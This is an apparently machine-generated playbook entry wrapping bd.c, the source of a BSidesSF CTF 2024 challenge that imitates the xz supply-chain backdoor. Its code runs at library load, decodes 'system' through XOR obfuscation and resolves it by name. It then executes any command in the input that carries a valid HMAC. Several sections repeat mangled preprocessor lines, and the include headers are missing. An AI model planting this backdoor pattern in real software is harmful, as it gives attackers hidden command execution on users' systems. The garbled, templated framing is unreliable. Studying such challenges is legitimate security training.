# bd

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E95820F2EF60AF44`
> Repository: BSidesSF/ctf-2024-release
> Original path: xzsupply/challenge/bd.c
> Source: https://github.com/BSidesSF/ctf-2024-release/blob/cec10dbf504f0ec5d92672fb51f4dc1299cdca73/xzsupply/challenge/bd.c
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 2024 Release
**Difficulty:** 

## Description

include "xzsupply.h" include  include  include  define MAX_CMD 512 define PFX_LEN 4

## Concept

include "xzsupply.h" include  include  include  define MAX_CMD 512 define PFX_LEN 4

## Objective

Use the documented bd script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- bd
- miscellaneous

## Phases

### analysis: Review the documented script

include "xzsupply.h" include  include  include  define MAX_CMD 512 define PFX_LEN 4

**Expected:** The script's inputs and assumptions match the target.

### exploitation: bd

Run the documented bd script with challenge-specific values.

```c
#include "xzsupply.h"
#include 
#include 
#include 

#define MAX_CMD 512
#define PFX_LEN 4

static int (*sptr)(const char *);
static const char *prefix = "<REDACTED_FLAG>";
static const char *bsides = "bsides";
static const char *dystopia = "dystopiawithoutai";
static const char *obfs = "\x11\x0a\x1a\x10\x00\x1e";
static HMAC_CTX verifier;

static int bdcb(char *src, size_t len) {
	char buf[MAX_CMD+8+SHA256_OUTPUT_SIZE];
	if (!sptr) {
		_exit(1);
	}
	char *p = memmem(src, len, prefix, PFX_LEN);
	if (!p) {
		return 0;
	}
	p += PFX_LEN;
	len -= (p-src);
	len -= PFX_LEN;
	char *e = memchr(src, '}', len);
	if (!e) {
		return 0;
	}
	size_t cmd_len = e-p;
	if (len - (cmd_len + 1) < SHA256_OUTPUT_SIZE) {
		return 0;
	}
	hmac_init(&verifier, dystopia, 8);
	hmac_update(&verifier, p, cmd_len);
	hmac_final(&verifier, buf);
	if (!hmac_cmp(buf, e+1, SHA256_OUTPUT_SIZE)) {
		memcpy(buf, p, cmd_len);
		buf[cmd_len] = '\0';
		sptr(buf);
		return 1;
	}
	return 0;
}

__attribute__ ((constructor))
static void bdctr(void) {
	char buf[16];
	void *handle = dlopen("libc.so.6", RTLD_LAZY);
	for (int i=0;i<16;i++) {
		buf[i] = (char)0;
	}
	for (int i=0;i<6;i++) {
		buf[i] = bsides[i] ^ obfs[i];
	}
	sptr = dlsym(handle, buf);
	prefix_callback(prefix, bdcb);
}

HMAC_CTX *get_h() {
	hmac_init(&verifier, dystopia, 8);
	return &verifier;
}
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `BSidesSF/ctf-2024-release`
- Path: `xzsupply/challenge/bd.c`
- Commit: `cec10dbf504f0ec5d92672fb51f4dc1299cdca73`
- URL: https://github.com/BSidesSF/ctf-2024-release/blob/cec10dbf504f0ec5d92672fb51f4dc1299cdca73/xzsupply/challenge/bd.c

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
